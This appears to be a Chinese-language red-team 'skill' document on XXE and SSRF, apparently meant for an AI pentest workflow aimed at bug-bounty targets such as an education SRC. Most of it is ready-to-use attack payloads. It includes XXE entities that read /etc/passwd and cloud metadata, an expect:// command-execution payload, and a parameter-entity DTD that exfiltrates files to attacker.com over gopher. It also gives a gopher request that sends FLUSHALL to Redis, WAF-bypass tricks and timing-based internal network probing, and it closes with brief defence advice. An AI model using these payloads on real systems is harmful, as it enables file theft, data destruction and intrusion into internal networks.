# XXE 与 SSRF 漏洞专项

> 基于《医科大学漏洞xxe (1).pdf》、《无回显SSRF(脱敏).pdf》内容整理，覆盖 XXE 与 SSRF 漏洞的高频利用手法。

---

## 一、XXE 漏洞

### 1.1 漏洞原理

**核心原理**：XML 解析器未禁用外部实体，导致攻击者可以读取本地文件、发起 SSRF 请求、执行系统命令。

**漏洞代码示例（PHP）**：
```php
// 不安全的 XML 解析
$xml = file_get_contents('php://input');
$dom = new DOMDocument();
$dom->loadXML($xml, LIBXML_NOENT | LIBXML_DTDLOAD);
echo $dom->saveXML();
```

**攻击Payload**：
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>
```

### 1.2 XXE 利用手法

**1. 读取本地文件**
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>
```

**2. 发起 SSRF 请求**
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
]>
<root>&xxe;</root>
```

**3. 执行系统命令（少数情况）**
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "expect://id">
]>
<root>&xxe;</root>
```

### 1.3 XXE 绕过技巧

**1. 使用 UTF-16 编码绕过 WAF**
```xml
<?xml version="1.0" encoding="UTF-16"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>
```

**2. 使用参数实体绕过 WAF**
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://attacker.com/xxe.dtd">
  %xxe;
]>
<root>test</root>

<!-- xxe.dtd 内容 -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; xxe SYSTEM 'gopher://attacker.com:8080/?%file;'>">
%eval;
%xxe;
```

**3. 使用内部实体绕过 WAF**
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY % int "<!ENTITY &#x25; xxe SYSTEM 'file:///etc/passwd'>">
  %int;
]>
<root>&xxe;</root>
```

---

## 二、SSRF 漏洞

### 2.1 漏洞原理

**核心原理**：服务端未校验用户提供的 URL，导致可以发起任意网络请求，读取内网资源、攻击内网服务。

**常见 SSRF 功能点**：
| 功能点 | 请求类型 | 危害等级 |
|--------|----------|----------|
| **图片下载** | GET | 中危 |
| **文件导入** | POST | 中危 |
| **Webhook** | POST | 高危 |
| **URL 预览** | GET | 低危 |

### 2.2 SSRF 利用手法

**1. 读取本地文件**
```
正常请求：
POST /api/fetch HTTP/1.1
{
    "url": "http://example.com/image.jpg"
}

攻击请求：
POST /api/fetch HTTP/1.1
{
    "url": "file:///etc/passwd"
}
```

**2. 攻击内网服务**
```
正常请求：
POST /api/fetch HTTP/1.1
{
    "url": "http://example.com/image.jpg"
}

攻击请求：
POST /api/fetch HTTP/1.1
{
    "url": "http://169.254.169.254/latest/meta-data/"
}
```

**3. 攻击 Redis**
```
正常请求：
POST /api/fetch HTTP/1.1
{
    "url": "http://example.com/image.jpg"
}

攻击请求（Redis 未授权访问）：
POST /api/fetch HTTP/1.1
{
    "url": "gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aflushall%0d%0a"
}
```

### 2.3 无回显 SSRF 利用（时间判断）

**核心原理**：通过响应时间判断内网地址是否存在。

**实战案例**：
```
1. 替换地址为 127.0.0.1（本地地址）
   响应时长：1.125 秒

2. 替换地址为 172.16.1.1（内网地址）
   响应时长：6 秒以上

3. 替换地址为 192.168.1.1（内网地址）
   响应时长：6 秒以上

结论：172.16.1.1 和 192.168.1.1 存在！
```

**利用工具**：
| 工具名 | 用途 | 下载地址 |
|--------|------|----------|
| **SSRF-Testing** | SSRF 利用框架 | https://github.com/assetnote/ssrf-osen-testing |
| **Gopherus** | 生成 Gopher 协议 Payload | https://github.com/tarunkant/gopherus |

---

## 三、XXE 与 SSRF 漏洞挖掘技巧

### 3.1 信息收集

**目标**：找到 XML 解析的功能点（文件上传、API 接口）

**常见功能点**：
| 功能点 | 请求类型 | 危害等级 |
|--------|----------|----------|
| **文件上传（XML 格式）** | POST multipart/form-data | 高危 |
| **API 接口（XML 格式）** | POST application/xml | 高危 |
| **Webhook（XML 格式）** | POST application/xml | 高危 |

### 3.2 漏洞测试

**步骤1：抓取请求包**
```
使用 Burp Suite 抓取文件上传的请求包：
POST /api/upload HTTP/1.1
Content-Type: application/xml

<?xml version="1.0" encoding="UTF-8"?>
<root>test</root>
```

**步骤2：检查是否有 XXE 防护**
```
检查项：
1. Content-Type 是否为 application/xml？
2. XML 声明是否包含 encoding 参数？
3. 响应中是否包含 /etc/passwd 的内容？
```

**步骤3：尝试 XXE Payload**
```
1. 读取本地文件：
   <?xml version="1.0" encoding="UTF-8"?>
   <!DOCTYPE foo [
     <!ENTITY xxe SYSTEM "file:///etc/passwd">
   ]>
   <root>&xxe;</root>

2. 发起 SSRF 请求：
   <?xml version="1.0" encoding="UTF-8"?>
   <!DOCTYPE foo [
     <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
   ]>
   <root>&xxe;</root>
```

---

## 四、与其他 Skill 的协同

### 4.1 协同矩阵

| 协同 Skill | 协同方式 | 典型场景 |
|------------|----------|----------|
| **api-tester** | XXE/SSRF 接口测试 | 测试 /api/upload、/api/fetch 等接口 |
| **js-reverse-mcp** | 前端 JS 中查找 XXE/SSRF 端点 | 在 JS 文件中搜索 upload、fetch 等关键词 |
| **pentest-workflow** | 作为 Phase 2 的测试项 | 在测试阶段，优先测试 XXE 与 SSRF 漏洞 |
| **memory** | XXE/SSRF 绕过技巧录入 | 发现新的 XXE/SSRF 绕过手法，录入 `06_vuln/` |

### 4.2 典型工作流

```
[目标：某教育 SRC]

Step 1：信息收集
    ↓
    找到 XML 解析的功能点（文件上传、API 接口）
    ↓
    观察是否接受 XML 格式

Step 2：漏洞测试（按优先级）
    ↓
    1. XXE 测试（读取本地文件）
    ↓
    2. XXE 绕过（使用 UTF-16 编码）
    ↓
    3. SSRF 测试（攻击内网服务）
    ↓
    4. 无回显 SSRF 利用（时间判断）

Step 3：漏洞利用
    ↓
    XXE → 读取 /etc/passwd
    ↓
    SSRF → 攻击 Redis（未授权访问）

Step 4：报告编写
    ↓
    归档至 work-space/[目标]/findings/
```

---

## 五、实战技巧总结

### 5.1 高效挖掘流程

```
1. 注册账号，进入文件上传页面
2. 抓取上传请求包，观察 Content-Type
3. 如果 Content-Type 为 application/xml → 可能存在 XXE 漏洞
4. 尝试 XXE Payload（读取 /etc/passwd）
5. 如果成功，继续利用（SSRF、读取数据库配置文件）
6. 如果失败，尝试绕过（UTF-16 编码、参数实体）
7. 所有方法都失败 → 放弃，换下一个目标
```

### 5.2 高频漏洞类型速查

| 漏洞类型 | 测试难度 | 赏金 | 出现频率 |
|----------|----------|------|----------|
| XXE（读取本地文件） | ⭐⭐ | 高危 500-5000 元 | ⭐⭐⭐ |
| XXE（SSRF） | ⭐⭐⭐ | 高危 500-5000 元 | ⭐⭐ |
| 无回显 SSRF（时间判断） | ⭐⭐⭐ | 中危 50-500 元 | ⭐⭐⭐ |
| SSRF（攻击 Redis） | ⭐⭐⭐ | 严重 5000-50000 元 | ⭐ |

---

## 六、防御建议

### 6.1 服务端防护

1. **禁用外部实体**：
   - PHP：在加载 XML 之前，使用 `libxml_disable_entity_loader(true);`
   - Java：使用 `DocumentBuilderFactory.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);`
   - Python：使用 `defusedxml` 库代替标准库

2. **禁用 DTD**：
   - 在所有 XML 解析器中，禁用 DTD（文档类型定义）

3. **输入校验**：
   - 禁止 XML 中包含 `<!DOCTYPE`、`<!ENTITY` 等关键词
   - 使用 WAF 拦截 XXE Payload

4. **SSRF 防护**：
   - 校验 URL 是否为白名单（如：`^https?://example\.com/.*$`）
   - 禁止访问内网地址（如：`169.254.169.254`、`127.0.0.1`）

### 6.2 客户端防护

1. **前端禁用 XML 上传**：
   - 增加攻击难度（但无法防止 Burp 抓包）

2. **使用 JSON 代替 XML**：
   - JSON 格式更安全，不容易出现 XXE 漏洞

---

**版本**：v1.0  
**最后更新**：2026-06-15  
**作者**：RedTeam Skill System（基于《XXE 与 SSRF》PDF 内容）  
**状态**：✅ 已完成
